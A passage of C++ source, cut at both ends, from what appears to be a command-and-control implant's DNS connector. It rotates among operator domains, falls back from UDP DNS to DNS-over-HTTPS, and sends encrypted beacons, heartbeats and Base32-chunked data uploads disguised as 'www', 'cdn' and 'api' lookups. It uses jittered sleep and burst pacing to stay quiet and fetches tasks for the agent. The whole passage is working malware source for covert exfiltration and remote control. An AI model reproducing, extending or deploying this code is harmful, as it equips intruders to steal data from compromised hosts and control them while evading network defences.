    this->initialized = TRUE;
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostsList(Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (this->domainCount == 0) {
        outPacker->Pack8(TRUE);
        outPacker->PackStringA((LPSTR)"No authoritative domains configured\n");
        return TRUE;
    }

    CHAR buf[4096] = { 0 };
    ULONG offset = 0;
    const CHAR* modeName = DNSRotationModeName(this->rotationMode);
    int header = snprintf(buf, sizeof(buf) - 1, "Rotation mode: %s\n", modeName);
    if (header > 0)
        offset = (ULONG)header;

    for (ULONG i = 0; i < this->domainCount; i++) {
        CHAR line[512] = { 0 };
        const CHAR* active = (i == this->currentDomainIndex) ? " (active)" : "";
        int n = snprintf(line, sizeof(line) - 1, "  [%lu] %s%s\n", i + 1, this->domainList[i], active);
        if (n > 0 && offset + n < sizeof(buf)) {
            memcpy(buf + offset, line, n);
            offset += n;
        }
    }
    buf[offset] = 0;

    outPacker->Pack8(TRUE);
    outPacker->PackStringA(buf);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostAdd(ULONG index, CHAR* host, WORD port, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (!host || StrLenA(host) == 0) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Invalid domain\n");
        return TRUE;
    }

    if (this->domainCount >= kMaxDomains) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Maximum number of domains reached\n");
        return TRUE;
    }

    if (index == 0xFFFFFFFF)
        index = this->domainCount;
    if (index > this->domainCount) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Index out of range\n");
        return TRUE;
    }

    CHAR cleanHost[256] = { 0 };
    CopyFirstDnsName(cleanHost, sizeof(cleanHost), host);
    if (!cleanHost[0]) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Invalid domain\n");
        return TRUE;
    }

    for (ULONG i = this->domainCount; i > index; i--) {
        memcpy(this->domainList[i], this->domainList[i - 1], sizeof(this->domainList[0]));
    }
    StrLCopyA(this->domainList[index], cleanHost, sizeof(this->domainList[0]));
    this->domainCount++;
    if (this->domainCount > 1 && index <= this->currentDomainIndex)
        this->currentDomainIndex++;
    if (this->pendingDomainSwitch && index <= this->pendingDomainIndex)
        this->pendingDomainIndex++;

    CHAR msg[512] = { 0 };
    snprintf(msg, sizeof(msg) - 1, "Domain added: %s\n", cleanHost);
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostRemove(ULONG index, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (index >= this->domainCount) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Index out of range\n");
        return TRUE;
    }

    if (this->domainCount <= 1) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Cannot remove the last domain\n");
        return TRUE;
    }

    CHAR removed[256] = { 0 };
    StrLCopyA(removed, this->domainList[index], sizeof(removed));

    for (ULONG i = index; i + 1 < this->domainCount; i++) {
        memcpy(this->domainList[i], this->domainList[i + 1], sizeof(this->domainList[0]));
    }
    memset(this->domainList[this->domainCount - 1], 0, sizeof(this->domainList[0]));
    ULONG oldIndex = this->currentDomainIndex;
    this->domainCount--;
    if (index < oldIndex)
        this->currentDomainIndex = oldIndex - 1;
    else if (index == oldIndex)
        this->currentDomainIndex = 0;
    else
        this->currentDomainIndex = oldIndex;
    if (this->currentDomainIndex >= this->domainCount)
        this->currentDomainIndex = 0;

    if (this->pendingDomainSwitch) {
        if (index < this->pendingDomainIndex)
            this->pendingDomainIndex--;
        else if (index == this->pendingDomainIndex) {
            this->pendingDomainSwitch = FALSE;
            this->pendingDomainIndex = 0;
        }
        if (this->pendingDomainIndex >= this->domainCount)
            this->pendingDomainIndex = 0;
    }

    CHAR msg[512] = { 0 };
    snprintf(msg, sizeof(msg) - 1, "Domain removed: %s\n", removed);
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostSetMode(ULONG mode, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (mode != ROTATION_MODE_ROUND_ROBIN && mode != ROTATION_MODE_FALLBACK && mode != ROTATION_MODE_RANDOM) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Mode must be 1 (round_robin), 2 (fallback) or 3 (random)\n");
        return TRUE;
    }

    this->rotationMode = mode;
    this->pendingDomainSwitch = FALSE;

    CHAR msg[128] = { 0 };
    snprintf(msg, sizeof(msg) - 1, "Domain rotation mode set to %s\n", DNSRotationModeName(mode));
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostSwitch(ULONG index, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (index >= this->domainCount) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Index out of range\n");
        return TRUE;
    }

    this->pendingDomainSwitch = TRUE;
    this->pendingDomainIndex = index;

    CHAR msg[512] = { 0 };
    snprintf(msg, sizeof(msg) - 1, "Switch to domain %lu (%s) scheduled after current exchange; mode will be set to fallback\n", index + 1, this->domainList[index]);
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

void ConnectorOpenMalleableDNS::CloseConnector()
{
    // Cleanup socket and cached resources
    CleanupSock();

    CleanupDoH();

    if (this->recvData) {
        MemFreeLocal((LPVOID*)&this->recvData, (ULONG)this->recvSize);
        this->recvData = NULL;
        this->recvSize = 0;
    }
    if (this->hiBeat && this->hiBeatSize) {
        memset(this->hiBeat, 0, this->hiBeatSize);
        MemFreeLocal((LPVOID*)&this->hiBeat, this->hiBeatSize);
        this->hiBeat = NULL;
        this->hiBeatSize = 0;
    }
    if (this->plainBeat && this->plainBeatSize) {
        memset(this->plainBeat, 0, this->plainBeatSize);
        MemFreeLocal((LPVOID*)&this->plainBeat, this->plainBeatSize);
        this->plainBeat = NULL;
        this->plainBeatSize = 0;
    }
    if (this->downBuf && this->downTotal) {
        MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
        this->downBuf = NULL;
        this->downTotal = 0;
        this->downFilled = 0;
    }
    if (this->pendingUpload && this->pendingUploadSize) {
        MemFreeLocal((LPVOID*)&this->pendingUpload, this->pendingUploadSize);
        this->pendingUpload = NULL;
        this->pendingUploadSize = 0;
    }
}

void ConnectorOpenMalleableDNS::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
    this->lastExchangeHadData = (plainData != NULL && plainSize > 0);
    BOOL appliedPendingSwitch = FALSE;

    if (g_Agent) {
        BYTE* dnsResolvers = g_Agent->config->profile.resolvers;
        if (dnsResolvers && dnsResolvers != (BYTE*)this->GetResolvers())
            this->UpdateResolvers(dnsResolvers);

        this->UpdateSleepDelay(g_Agent->config->sleep_delay);
        this->UpdateBurstConfig(g_Agent->config->profile.burst_enabled, g_Agent->config->profile.burst_sleep, g_Agent->config->profile.burst_jitter);

        ULONG now = DnsNow();
        if (this->nextForcePollTick == 0)
            this->nextForcePollTick = now + 1500 + (now & 0x3FF);

        BOOL idle = !this->lastExchangeHadData && !this->IsBusy() && (this->pendingUpload == NULL);
        if (idle && now >= this->nextForcePollTick) {
            ULONG baseSleep = this->sleepDelaySeconds;
            ULONG interval = baseSleep * 3000;
            if (interval < 6000) interval = 6000;
            if (interval > 60000) interval = 60000;
            interval += (now & 0x3FF);
            this->nextForcePollTick = now + interval;

            if (!this->IsForcePollPending())
                this->ForcePollOnce();
        }
    }

    // Handle pending upload retry
    if (this->pendingUpload && this->pendingUploadSize) {
        ULONG now = DnsNow();
        if (now >= this->nextUploadAttemptTick) {
            this->SendData(this->pendingUpload, this->pendingUploadSize);
            if (this->lastQueryOk) {
                MemFreeLocal((LPVOID*)&this->pendingUpload, this->pendingUploadSize);
                this->pendingUpload = NULL;
                this->pendingUploadSize = 0;
                this->uploadBackoffMs = 0;
                this->nextUploadAttemptTick = 0;
                if (this->pendingDomainSwitch) {
                    this->ApplyPendingDomainSwitch();
                    appliedPendingSwitch = TRUE;
                }
            }
            else {
                ULONG base = this->uploadBackoffMs ? this->uploadBackoffMs : 500;
                ULONG next = base * 2;
                if (next > 30000) next = 30000;
                this->uploadBackoffMs = next;
                ULONG tick = DnsNow();
                this->nextUploadAttemptTick = tick + this->uploadBackoffMs + (tick & 0x3FF);
            }
        }
        else {
            this->SendData(NULL, 0);
        }
    }
    else if (plainData && plainSize > 0) {
        BYTE* payload = plainData;
        ULONG payloadLen = plainSize;
        BYTE  flags = 0;

        const ULONG minCompressSize = 512;
        if (payloadLen > minCompressSize) {
            BYTE* compBuf = NULL;
            ULONG compLen = 0;
            if (DnsCodec::Compress(payload, payloadLen, &compBuf, &compLen) && compBuf && compLen > 0 && compLen < payloadLen) {
                payload = compBuf;
                payloadLen = compLen;
                flags = 1;
            }
        }

        ULONG sessionLen = 1 + 4 + payloadLen;
        BYTE* sessionBuf = (BYTE*)MemAllocLocal(sessionLen);
        BYTE* sendBuf = NULL;
        ULONG sendLen = 0;
        BYTE* encryptedBuf = NULL;
        ULONG encryptedLen = 0;

        if (sessionBuf) {
            sessionBuf[0] = flags;
            sessionBuf[1] = (BYTE)(plainSize & 0xFF);
            sessionBuf[2] = (BYTE)((plainSize >> 8) & 0xFF);
            sessionBuf[3] = (BYTE)((plainSize >> 16) & 0xFF);
            sessionBuf[4] = (BYTE)((plainSize >> 24) & 0xFF);
            memcpy(sessionBuf + 5, payload, payloadLen);
            if (EncryptSessionData(sessionBuf, sessionLen, sessionKey, &encryptedBuf, &encryptedLen)) {
                sendBuf = encryptedBuf;
                sendLen = encryptedLen;
            }
        }

        this->SendData(sendBuf, sendLen);

        // Handle failed upload - store for retry
        if (!this->lastQueryOk && sendBuf && sendLen) {
            this->pendingUpload = (BYTE*)MemAllocLocal(sendLen);
            if (this->pendingUpload) {
                memcpy(this->pendingUpload, sendBuf, sendLen);
                this->pendingUploadSize = sendLen;
                this->uploadBackoffMs = 500;
                ULONG tick = DnsNow();
                this->nextUploadAttemptTick = tick + this->uploadBackoffMs + (tick & 0x3FF);
            }
        }

        if (sessionBuf)
            MemFreeLocal((LPVOID*)&sessionBuf, sessionLen);
        if (encryptedBuf)
            MemFreeLocal((LPVOID*)&encryptedBuf, encryptedLen);

        if ((flags & 0x1) && payload && payload != plainData)
            MemFreeLocal((LPVOID*)&payload, payloadLen);

        if (this->lastQueryOk && this->pendingDomainSwitch) {
            this->ApplyPendingDomainSwitch();
            appliedPendingSwitch = TRUE;
        }
    }
    else {
        this->SendData(NULL, 0);
        if (this->lastQueryOk && this->pendingDomainSwitch) {
            this->ApplyPendingDomainSwitch();
            appliedPendingSwitch = TRUE;
        }
    }

    if (this->recvSize > 0 && this->recvData && !LooksLikeTaskBuffer(this->recvData, (ULONG)this->recvSize)) {
        BYTE* plainResponse = NULL;
        ULONG plainResponseSize = 0;
        if (DecryptSessionData(this->recvData, (ULONG)this->recvSize, sessionKey, &plainResponse, &plainResponseSize)) {
            this->RecvClear();
            this->recvData = plainResponse;
            this->recvSize = (int)plainResponseSize;
        }
    }

    if (!appliedPendingSwitch)
        this->ApplyDomainRotation();
}

void ConnectorOpenMalleableDNS::UpdateSessionKey(BYTE* sessionKey)
{
    if (!sessionKey || !this->plainBeat || this->plainBeatSize <= 64)
        return;

    memcpy(this->plainBeat + 48, sessionKey, 16);

    BYTE* encryptedBeat = NULL;
    ULONG encryptedBeatSize = 0;
    if (!BuildSessionEnvelope(this->plainBeat, this->plainBeatSize, sessionKey, this->rsa_public_n, this->rsa_public_e, &encryptedBeat, &encryptedBeatSize))
        return;

    if (this->hiBeat && this->hiBeatSize) {
        memset(this->hiBeat, 0, this->hiBeatSize);
        MemFreeLocal((LPVOID*)&this->hiBeat, this->hiBeatSize);
    }

    this->hiBeat = encryptedBeat;
    this->hiBeatSize = encryptedBeatSize;
    this->hiOffset = 0;
    this->hiSent = FALSE;
    this->hiRetries = kMaxRetries;
}

void ConnectorOpenMalleableDNS::Sleep(int wakeupEvent, ULONG workingSleep, ULONG sleepDelay, ULONG jitter, BOOL hasOutput)
{
    BOOL isBusy = this->IsBusy();
    BOOL burst = isBusy || (this->lastUpTotal >= 1024) || (this->lastDownTotal >= 1024) || hasOutput;

    if (burst && this->profile.burst_enabled) {
        ULONG burstMs = this->profile.burst_sleep;
        ULONG burstJitter = this->profile.burst_jitter;
        if (burstMs == 0)
            burstMs = 50;

        if (burstJitter > 0 && burstJitter <= 90) {
            ULONG jitterRange = (burstMs * burstJitter) / 100;
            ULONG jitterDelta = DnsNow() % (jitterRange + 1);
            burstMs = burstMs - (jitterRange / 2) + jitterDelta;
            if (burstMs < 10)
                burstMs = 10;
        }
        mySleep(burstMs);
        this->ResetTrafficTotals();
    }
    else {
        WaitMaskWithEvent(wakeupEvent, workingSleep, sleepDelay, jitter);
        if (burst)
            this->ResetTrafficTotals();
    }
}

void ConnectorOpenMalleableDNS::UpdateResolvers(BYTE* resolvers)
{
    this->profile.resolvers = resolvers;
    ParseResolvers((CHAR*)resolvers);
}

void ConnectorOpenMalleableDNS::UpdateBurstConfig(ULONG enabled, ULONG sleepMs, ULONG jitterPct)
{
    this->profile.burst_enabled = enabled;
    this->profile.burst_sleep = sleepMs;
    this->profile.burst_jitter = jitterPct;
}

void ConnectorOpenMalleableDNS::GetBurstConfig(ULONG* enabled, ULONG* sleepMs, ULONG* jitterPct)
{
    if (enabled)   *enabled = this->profile.burst_enabled;
    if (sleepMs)   *sleepMs = this->profile.burst_sleep;
    if (jitterPct) *jitterPct = this->profile.burst_jitter;
}

void ConnectorOpenMalleableDNS::UpdateSleepDelay(ULONG sleepSeconds)
{
    this->sleepDelaySeconds = sleepSeconds;
}

void ConnectorOpenMalleableDNS::ApplyDomainRotation()
{
    if (this->domainCount <= 1)
        return;

    if (this->rotationMode == ROTATION_MODE_FALLBACK) {
        if (!this->lastQueryOk)
            this->RotateDomain();
        return;
    }

    if (this->rotationMode == ROTATION_MODE_RANDOM) {
        this->currentDomainIndex = GenerateRandom32() % this->domainCount;
        return;
    }

    this->RotateDomain();
}

void ConnectorOpenMalleableDNS::ApplyPendingDomainSwitch()
{
    if (!this->pendingDomainSwitch)
        return;

    if (this->domainCount > 0 && this->pendingDomainIndex < this->domainCount)
        this->currentDomainIndex = this->pendingDomainIndex;

    this->rotationMode = ROTATION_MODE_FALLBACK;
    this->pendingDomainSwitch = FALSE;
    this->pendingDomainIndex = 0;
}

BOOL ConnectorOpenMalleableDNS::QueryUdpWithRotation(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;

    if (this->resolverCount == 0)
        return FALSE;

    for (ULONG i = 0; i < this->resolverCount; ++i) {
        ULONG idx = (this->currentResolverIndex + i) % this->resolverCount;
        CHAR* resolver = this->resolverList[idx];
        if (!resolver || !*resolver) continue;

        ULONG nowTick = DnsNow();
        if (this->resolverDisabledUntil[idx] && nowTick < this->resolverDisabledUntil[idx])
            continue;

        if (QuerySingle(qname, resolver, qtypeStr, outBuf, outBufSize, outSize)) {
            this->currentResolverIndex = idx;
            this->resolverFailCount[idx] = 0;
            this->resolverDisabledUntil[idx] = 0;
            return TRUE;
        }

        this->resolverFailCount[idx]++;

        if (this->resolverFailCount[idx] >= kMaxFailCount) {
            ULONG backoff = 30000;
            if (this->sleepDelaySeconds > 0) {
                ULONG b = this->sleepDelaySeconds * 2000;
                if (b < 5000) b = 5000;
                if (b > 30000) b = 30000;
                backoff = b;
            }
            ULONG currentTick = DnsNow();
            ULONG jitter = currentTick & 0x0FFF;
            this->resolverDisabledUntil[idx] = currentTick + backoff + jitter;
            this->resolverFailCount[idx] = 0;
        }
    }
    return FALSE;
}

BOOL ConnectorOpenMalleableDNS::QueryWithRotation(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;

    switch (this->dnsMode) {
        case DNS_MODE_UDP:
            return QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        case DNS_MODE_DOH:
            return QueryDoHWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        case DNS_MODE_UDP_FALLBACK:
            if (QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize))
                return TRUE;
            return QueryDoHWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        case DNS_MODE_DOH_FALLBACK:
            if (QueryDoHWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize))
                return TRUE;
            return QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        default:
            return QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);
    }
}

// Private helper: Send heartbeat (HB) request
void ConnectorOpenMalleableDNS::SendHeartbeat()
{
    CHAR qnameA[512];
    ULONG hbNonce = DnsNow() ^ (this->seq * 7919);
    BYTE hbData[kAckDataSize];
    BYTE* encryptedData = NULL;
    ULONG encryptedSize = 0;
    BuildAckData(hbData, this->downAckOffset, hbNonce, this->downTaskNonce);
    if (!EncryptSessionData(hbData, kAckDataSize, g_Agent->SessionKey, &encryptedData, &encryptedSize))
        return;

    CHAR hbLabel[128] = { 0 };
    DnsCodec::Base32Encode(encryptedData, encryptedSize, hbLabel, sizeof(hbLabel));
    MemFreeLocal((LPVOID*)&encryptedData, encryptedSize);

    ULONG hbLogicalSeq = this->seq + 1;
    ULONG hbWireSeq = BuildWireSeq(hbLogicalSeq, kDnsSignalBits);
    DnsCodec::BuildQName(this->sid, "hb", hbWireSeq, this->idx, hbLabel, this->CurrentDomain(), qnameA, sizeof(qnameA));

    BYTE ipBuf[16];
    ULONG ipSize = 0;
    if (QueryWithRotation(qnameA, "A", ipBuf, sizeof(ipBuf), &ipSize) && ipSize >= 4) {
        this->lastQueryOk = TRUE;
        this->consecutiveFailures = 0;

        // Parse HB response: [flags:1][reserved:3]
        // Flags: 0x01 = has pending tasks, 0x02 = needs_reset
        BYTE flags = ipBuf[0];
        BOOL hasPending = (flags & 0x01) != 0;
        BOOL needsReset = (flags & 0x02) != 0;

        if (needsReset) {
            // Server indicates our upload was lost - reset upload state
            this->uploadNeedsReset = TRUE;
            ResetUploadState();
        }

        if (!hasPending) {
            this->seq++;
            this->downAckOffset = 0;
            this->hasPendingTasks = FALSE;
            return;
        }
        this->hasPendingTasks = TRUE;
        this->seq++;
    }
    else {
        this->lastQueryOk = FALSE;
        this->consecutiveFailures++;

        if (this->consecutiveFailures >= 5) {
            this->hasPendingTasks = FALSE;
            this->downAckOffset = 0;
            // Don't reset downBuf/downTotal - keep download state if in progress
        }
    }
}

// Private helper: Send ACK after upload
void ConnectorOpenMalleableDNS::SendAck()
{
    ULONG ackNonce = DnsNow() ^ (this->seq * 7919) ^ 0xACEACE;
    BYTE ackData[kAckDataSize];
    BYTE* encryptedData = NULL;
    ULONG encryptedSize = 0;
    BuildAckData(ackData, this->downAckOffset, ackNonce, this->downTaskNonce);
    if (!EncryptSessionData(ackData, kAckDataSize, g_Agent->SessionKey, &encryptedData, &encryptedSize))
        return;

    CHAR ackLabel[128] = { 0 };
    DnsCodec::Base32Encode(encryptedData, encryptedSize, ackLabel, sizeof(ackLabel));
    MemFreeLocal((LPVOID*)&encryptedData, encryptedSize);

    CHAR ackQname[256];
    DnsCodec::BuildQName(this->sid, "hb", ++this->seq, this->idx, ackLabel, this->CurrentDomain(), ackQname, sizeof(ackQname));

    BYTE tmp[16];
    ULONG tmpSize = 0;
    QueryWithRotation(ackQname, "A", tmp, sizeof(tmp), &tmpSize);
}

// Private helper: Finalize completed download
void ConnectorOpenMalleableDNS::FinalizeDownload()
{
    BYTE* finalBuf = this->downBuf;
    ULONG finalSize = this->downTotal;

    if (this->downTotal > kFrameHeaderSize) {
        BYTE flags = this->downBuf[0];
        ULONG orig = 0;
        orig |= (ULONG)this->downBuf[5];
        orig |= ((ULONG)this->downBuf[6] << 8);
        orig |= ((ULONG)this->downBuf[7] << 16);
        orig |= ((ULONG)this->downBuf[8] << 24);

        if ((flags & 0x1) && orig > 0 && orig <= kMaxDownloadSize) {
            // Compressed data
            BYTE* outBuf = NULL;
            if (DnsCodec::Decompress(this->downBuf + kFrameHeaderSize, this->downTotal - kFrameHeaderSize, &outBuf, orig) && outBuf) {
                finalBuf = outBuf;
                finalSize = orig;
                MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
                this->downBuf = NULL;
            }
        }
        else if (flags == 0 && orig > 0 && orig <= this->downTotal - kFrameHeaderSize) {
            // Uncompressed data
            BYTE* outBuf = (BYTE*)MemAllocLocal(orig);
            if (outBuf) {
                memcpy(outBuf, this->downBuf + kFrameHeaderSize, orig);
                finalBuf = outBuf;
                finalSize = orig;
                MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
                this->downBuf = NULL;
            }
        }
    }

    this->recvData = finalBuf;
    this->recvSize = (int)finalSize;
    this->lastDownTotal = finalSize;
    this->downAckOffset = this->downTotal;
    this->downBuf = NULL;
    this->downTotal = 0;
    this->downFilled = 0;
    this->hasPendingTasks = FALSE;
}

void ConnectorOpenMalleableDNS::SendData(BYTE* data, ULONG data_size)
{
    ULONG pkt = this->pktSize ? this->pktSize : kDefaultPktSize;
    if (pkt > kMaxPktSize)
        pkt = kMaxPktSize;

    CHAR dataLabel[1024];
    CHAR qname[512];

    // HI carries a 4096-bit RSA envelope, so fragment it across multiple QNAMEs.
    if (!this->hiSent && this->hiBeat && this->hiBeatSize) {
        ULONG maxChunk = pkt;
        if (maxChunk > kMaxSafeFrame)
            maxChunk = kMaxSafeFrame;
        if (maxChunk <= 8)
            maxChunk = kMaxSafeFrame;
        maxChunk -= 8;

        while (this->hiOffset < this->hiBeatSize) {
            ULONG chunk = this->hiBeatSize - this->hiOffset;
            if (chunk > maxChunk)
                chunk = maxChunk;

            ULONG frameSize = 8 + chunk;
            BYTE* frame = (BYTE*)MemAllocLocal(frameSize);
            if (!frame)
                return;
            WriteBE32(frame, this->hiBeatSize);
            WriteBE32(frame + 4, this->hiOffset);
            memcpy(frame + 8, this->hiBeat + this->hiOffset, chunk);

            memset(dataLabel, 0, sizeof(dataLabel));
            memset(qname, 0, sizeof(qname));
            if (!DnsCodec::BuildDataLabels(frame, frameSize, this->labelSize, dataLabel, sizeof(dataLabel))) {
                MemFreeLocal((LPVOID*)&frame, frameSize);
                return;
            }
            MemFreeLocal((LPVOID*)&frame, frameSize);

            ULONG hiWireSeq = BuildWireSeq(++this->seq, kDnsSignalBits);
            DnsCodec::BuildQName(this->sid, "www", hiWireSeq, this->idx, dataLabel, this->CurrentDomain(), qname, sizeof(qname));

            BYTE tmp[512];
            ULONG tmpSize = 0;
            this->lastQueryOk = QueryWithRotation(qname, this->qtype, tmp, sizeof(tmp), &tmpSize);
            if (!this->lastQueryOk) {
                if (this->hiRetries > 0)
                    this->hiRetries--;
                return;
            }
            this->hiOffset += chunk;
        }

        this->hiSent = TRUE;
        this->hiOffset = 0;
        this->consecutiveFailures = 0;
    }

    // Handle data upload
    if (data && data_size) {
        this->lastQueryOk = TRUE;
        ULONG total = data_size;
        ULONG maxChunk = pkt;
        if (maxChunk <= kHeaderSize)
            maxChunk = kHeaderSize + 1;
        maxChunk -= kHeaderSize;

        if (maxChunk + kHeaderSize > kMaxSafeFrame)
            maxChunk = kMaxSafeFrame - kHeaderSize;

        if (total > kMaxUploadSize)
            total = kMaxUploadSize;

        // Reset upload tracking state
        ResetUploadState();
        this->uploadStartTime = DnsNow();

        ULONG seqForSend = ++this->seq;
        ULONG offset = 0;
        BOOL uploadComplete = FALSE;
        int maxUploadRetries = 5;

        while (!uploadComplete && maxUploadRetries > 0) {
            // Find next unconfirmed offset
            ULONG sendOffset = offset;
            while (sendOffset < total && IsOffsetConfirmed(sendOffset)) {
                sendOffset += maxChunk;
            }

            if (sendOffset >= total) {
                // All offsets confirmed
                uploadComplete = TRUE;
                break;
            }

            ULONG chunk = total - sendOffset;
            if (chunk > maxChunk)
                chunk = maxChunk;

            ULONG frameSize = kHeaderSize + chunk;
            BYTE* frame = (BYTE*)MemAllocLocal(frameSize);
            if (!frame)
                return;

            DNS_META_V1 meta;
            MetaV1Init(&meta);
            if (this->downAckOffset > 0) {
                meta.metaFlags |= 0x01;
                meta.downAckOffset = this->downAckOffset;
            }
            memcpy(frame, &meta, kMetaSize);
            WriteBE32(frame + kMetaSize, total);
            WriteBE32(frame + kMetaSize + 4, sendOffset);
            memcpy(frame + kHeaderSize, data + sendOffset, chunk);

            BYTE* encryptedFrame = NULL;
            ULONG encryptedFrameSize = 0;
            if (!EncryptSessionData(frame, frameSize, g_Agent->SessionKey, &encryptedFrame, &encryptedFrameSize)) {
                MemFreeLocal((LPVOID*)&frame, frameSize);
                return;
            }
            MemFreeLocal((LPVOID*)&frame, frameSize);

            memset(dataLabel, 0, sizeof(dataLabel));
            if (!DnsCodec::BuildDataLabels(encryptedFrame, encryptedFrameSize, this->labelSize, dataLabel, sizeof(dataLabel))) {
                MemFreeLocal((LPVOID*)&encryptedFrame, encryptedFrameSize);
                return;
            }
            MemFreeLocal((LPVOID*)&encryptedFrame, encryptedFrameSize);

            ULONG putWireSeq = BuildWireSeq(seqForSend, kDnsSignalBits);
            DnsCodec::BuildQName(this->sid, "cdn", putWireSeq, this->idx, dataLabel, this->CurrentDomain(), qname, sizeof(qname));

            BYTE tmp[512];
            ULONG tmpSize = 0;
            BOOL putOk = FALSE;
            for (int retry = 0; retry < 3 && !putOk; retry++) {
                if (retry > 0) {
                    DnsDelay(100 + (DnsNow() % 50));
                }
                putOk = QueryWithRotation(qname, this->qtype, tmp, sizeof(tmp), &tmpSize);
            }

            if (!putOk) {
                this->lastQueryOk = FALSE;
                maxUploadRetries--;
                continue;
            }

            // Parse PUT ACK response
            ULONG nextExpected = 0;
            BOOL complete = FALSE;
            BOOL needsReset = FALSE;
            if (tmpSize >= 4 && ParsePutAckResponse(tmp, tmpSize, &nextExpected, &complete, &needsReset)) {
                if (needsReset) {
                    // Server requested upload reset - restart from beginning
                    ResetUploadState();
                    offset = 0;
                    maxUploadRetries--;
                    continue;
                }
                if (complete) {
                    uploadComplete = TRUE;
                    break;
                }
                // Mark current offset as confirmed
                MarkOffsetConfirmed(sendOffset);
                this->lastAckNextExpected = nextExpected;

                // Check if server expects a different offset (gap detected)
                if (nextExpected < sendOffset && !IsOffsetConfirmed(nextExpected))
                    // Server wants us to resend an earlier fragment
                    offset = nextExpected;
                else
                    offset = sendOffset + chunk;
            }
            else {
                // Failed to parse response, assume current offset is ok and continue
                MarkOffsetConfirmed(sendOffset);
                offset = sendOffset + chunk;
            }

            // Inter-fragment pacing
            if (this->profile.burst_enabled && this->profile.burst_sleep > 0) {
                // Burst ON: use burst_sleep (milliseconds)
                ULONG pacing = this->profile.burst_sleep;
                ULONG jitterPct = this->profile.burst_jitter;
                if (jitterPct > 0 && jitterPct <= 90) {
                    ULONG jitterRange = (pacing * jitterPct) / 100;
                    ULONG jitterDelta = DnsNow() % (jitterRange + 1);
                    pacing = pacing - (jitterRange / 2) + jitterDelta;
                    if (pacing < 10) pacing = 10;
                }
                DnsDelay(pacing);
            }
            else if (this->sleepDelaySeconds > 0) {
                // Burst OFF: use sleep_delay (seconds -> milliseconds)
                ULONG pacing = this->sleepDelaySeconds * 1000;
                DnsDelay(pacing);
            }
        }

        if (uploadComplete || offset >= total) {
            this->lastUpTotal = total;
            this->lastQueryOk = TRUE;
            this->consecutiveFailures = 0;
        }
        else {
            this->lastQueryOk = FALSE;
            this->consecutiveFailures++;

            if (this->consecutiveFailures >= 5) {
                this->hasPendingTasks = FALSE;
            }
        }

        // Send ACK if needed
        if (this->downAckOffset > 0)
            SendAck();
        return;
    }

    // Send heartbeat if no pending download and no pending tasks
    // Also send heartbeat if connection was lost (consecutiveFailures > 0) to recover
    if (!this->forcePoll && !this->downBuf && (!this->hasPendingTasks || this->consecutiveFailures > 0)) {
        SendHeartbeat();
        // If heartbeat indicates pending tasks, continue to API request
        if (!this->hasPendingTasks)
            return;
    }

    if (this->forcePoll)
        this->forcePoll = FALSE;

    // Handle download (GET)
    ULONG reqOffset = this->downFilled;
    ULONG nonce = DnsNow() ^ (this->seq << 16) ^ (reqOffset * 31337);

    BYTE reqData[kReqDataSize];
    BYTE* encryptedReq = NULL;
    ULONG encryptedReqSize = 0;
    WriteBE32(reqData, reqOffset);
    WriteBE32(reqData + 4, nonce);
    if (!EncryptSessionData(reqData, kReqDataSize, g_Agent->SessionKey, &encryptedReq, &encryptedReqSize))
        return;

    CHAR reqLabel[128];
    memset(reqLabel, 0, sizeof(reqLabel));
    DnsCodec::Base32Encode(encryptedReq, encryptedReqSize, reqLabel, sizeof(reqLabel));
    MemFreeLocal((LPVOID*)&encryptedReq, encryptedReqSize);

    ULONG logicalSeq = ++this->seq;
    ULONG getWireSeq = BuildWireSeq(logicalSeq, kDnsSignalBits);
    memset(qname, 0, sizeof(qname));
    DnsCodec::BuildQName(this->sid, "api", getWireSeq, this->idx, reqLabel, this->CurrentDomain(), qname, sizeof(qname));

    BYTE respBuf[1024];
    ULONG respSize = 0;
    if (QueryWithRotation(qname, this->qtype, respBuf, sizeof(respBuf), &respSize) && respSize > 0) {
        this->lastQueryOk = TRUE;
        this->consecutiveFailures = 0;

        // Check for "no data" response: "OK" or empty/small response
        if ((respSize == 2 && respBuf[0] == 'O' && respBuf[1] == 'K') ||
            (respSize <= 4)) {
            this->hasPendingTasks = FALSE;  // Reset flag when server says "no data"
